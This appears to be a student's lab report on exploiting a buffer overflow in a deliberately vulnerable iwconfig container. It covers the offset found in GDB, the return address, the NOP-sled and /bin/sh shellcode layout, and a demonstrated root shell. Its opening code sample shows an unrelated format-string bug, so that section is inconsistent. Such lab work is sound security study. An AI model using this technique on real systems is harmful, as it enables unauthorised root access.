//////////////////////Exploiting the iwconfig Vulnerability//////////////////////

Report of exploit.py
Further commentary can be found in the script exploit.py

//////////////////////Idea

Taking advantage of variadic function printf being used as printf(message); (without specifying arguement type and size)

int main(int argc, char \*_ argv) {
if (argc != 2) {
printf("Usage: %s <prompt>\n", argv[0]);
return 1;
}
setresuid(0, 0, 0);
char buffer[strlen(argv[1]) + 1];
strcpy(buffer, argv[1]);
char _ message = calloc(strlen(argv[1]) + 1337, sizeof(char));
if (!message) {
printf("Memory allocation failed\n");
return 1;
}
sprintf(message, "Prompt received: %s!\n", argv[1]);
printf(message);
// I think I should remove the line below and will be safe. Will I?
process();
free(message);
return 0;
}

//////////////////////Workflow

1. Exploit Layout and shellcode initialization
   Created a layout for exploit.py with placeholder values
   exploit.py generates a payload consisting of four main components:
   [ padding ][ return address ][ NOP sled ][ shellcode ]
   Padding fills the vulnerable buffer and reaches the saved return address.
   Return address overwrites the saved return pointer and redirects execution.
   NOP sled increases reliability by allowing execution to land anywhere within a safe region. A relatively big nopsled is being used so that we don't inject too many nops and become easily noticable while also providing some flexibility in case of minor variations in the return address from execution to execution
   which can happen due to factors like ASLR (Address Space Layout Randomization) and other memory management techniques used by the operating system to enhance security. Therefore, I initialized it with 4000B of no-operations. Even with ASLR disabled, small variations in the stack layout or environment size can slightly change the exact stack address.
   Shellcode initialized with binary that executes /bin/sh and is derived from course's presentation slides.

2. Determining the Overflow
   Experimented with different padding sizes to see at which configuration a segfault occured (over 67B)
   used GDB iwconfig with input run $(python3 -c 'print("A"\*67 + "BBBB")'), inspected the registers
   eax 0xf7e282bf -136150337
   ecx 0xffffffff -1
   edx 0xf7e93e14 -135709164
   ebx 0x424242 4342338
   esp 0xffffd190 0xffffd190
   ebp 0xffffd538 0xffffd538
   esi 0xffffd590 -10864
   edi 0xf7ffcb80 -134231168
   eip 0x804a61c 0x804a61c <print_info+132>
   eflags 0x10286 [ PF SF IF RF ]
   and noticed that in order to overwrite the address (eip) and not just other variables on the stack the padding would have to be 76B
   (noticed eip finally is filled with ascii Bs)
   eax 0xffffffed -19
   ecx 0x8913 35091
   edx 0xffffffb8 -72
   ebx 0x41414141 1094795585
   esp 0xffffd170 0xffffd170
   ebp 0x41414141 0x41414141
   esi 0xffffd580 -10880
   edi 0xf7ffcb80 -134231168
   eip 0x42424242 0x42424242
   eflags 0x10286 [ PF SF IF RF ]

3. Determining the Stack Address
   After forcing a crash, I examined the kernel logs.

   user@c5b194745d1b:/workdir$ iwconfig $(python3 -c 'print("A"*76 + "BBBB")')
   Segmentation fault
   user@c5b194745d1b:/workdir$ dmesg | tail
   [ 5974.178724] CPU: 3 PID: 48879 Comm: iwconfig Not tainted 6.6.87.2-microsoft-standard-WSL2 #1
   [ 5974.178726] RIP: 0023:0x42424242
   [ 5974.178778] Code: Unable to access opcode bytes at 0x42424218.
   [ 5974.178779] RSP: 002b:00000000ffffd1a0 EFLAGS: 00010286

   RSP: 002b:00000000ffffd1a0
   This revealed the approximate location of the payload on the stack.
   the CPU approximately does:
   RIP = [RSP] (pop return address)
   RSP = RSP + 4
   So RSP moves forward after the return (to higher addresses).
   The overwritten return address is below the RSP value.
   Using this information, I selected the return address:
   ret = b'\x20\xd1\xff\xff' and got
   Error : unrecognised wireless request "�������������������������������������������������������������������������������������������������������1�Ph//shh/bin����°
   the unknown characters are the nopsled, followed by the shellcode (by changing the nopsled size we can see the effect on the output, confirming
   that)

   I only noticed that behavior when the 2 LSB were \x20. I found out they represent the ASCII space character.
   And the message printed comes from this piece of code from the iwconfig.c file:

#endif /_ WIRELESS_EXT > 10 _/

      /* ---------- Other ---------- */
      /* Here we have an unrecognised arg... */
      fprintf(stderr, "Error : unrecognised wireless request \"%s\"\n",
          args[i]);
      return(-1);
    }		/* for(index ... */

return(0);
}

So the \x20 digits split arg[1] into 2 arguments, the latter of which is printed

So I changed it once again to 0xffffd170 which pointed to the NOP sled and the exploit finally worked.

4. Further Experimented with changing the nopsled's size and return address
   Keeping the return address at 0xffffd170, I noticed that the smallest NOPsled that would successfully lead to root access is one of 6 bytes.
   Return addresses taht worked with the 6B nopsled were 0xffffd170 up to 0xffffd176. That would mean that if the nopsled were to be zero, the
   shellcode would have to start at 0xffffd170. However I only got illegal instruction warnings as I proceeded to remove the nopsled. Illegal
   instruction occurs because execution starts in the middle of a shellcode instruction, producing an invalid opcode. That means the return
   address uncertainty is about 6 bytes.

//////////////////////Exploit run: (must add bash at first instruction)

root@alexandra:~/hack/hw0-26-alexandrazrmp# docker run --rm --privileged -v `pwd`/exploit.py:/exploit.py -it ethan42/iwconfig:vulnerable
ASLR has been disabled for this system. To re-enable it, run:
echo 2 | sudo tee /proc/sys/kernel/randomize_va_space
lo no wireless extensions.

eth0 no wireless extensions.

root@alexandra:~/hack/hw0-26-alexandrazrmp# docker run --rm --privileged -v `pwd`/exploit.py:/exploit.py -it ethan42/iwconfig:vulnerable bash
ASLR has been disabled for this system. To re-enable it, run:
echo 2 | sudo tee /proc/sys/kernel/randomize_va_space
user@fd9eaff5acee:/workdir$ iwconfig
lo no wireless extensions.

eth0 no wireless extensions.

user@fd9eaff5acee:/workdir$ iwconfig foo
foo No such device

user@fd9eaff5acee:/workdir$ python3 /exploit.py > payload
user@fd9eaff5acee:/workdir$ whoami
user
user@fd9eaff5acee:/workdir$ iwconfig `cat payload`

# whoami

root

#
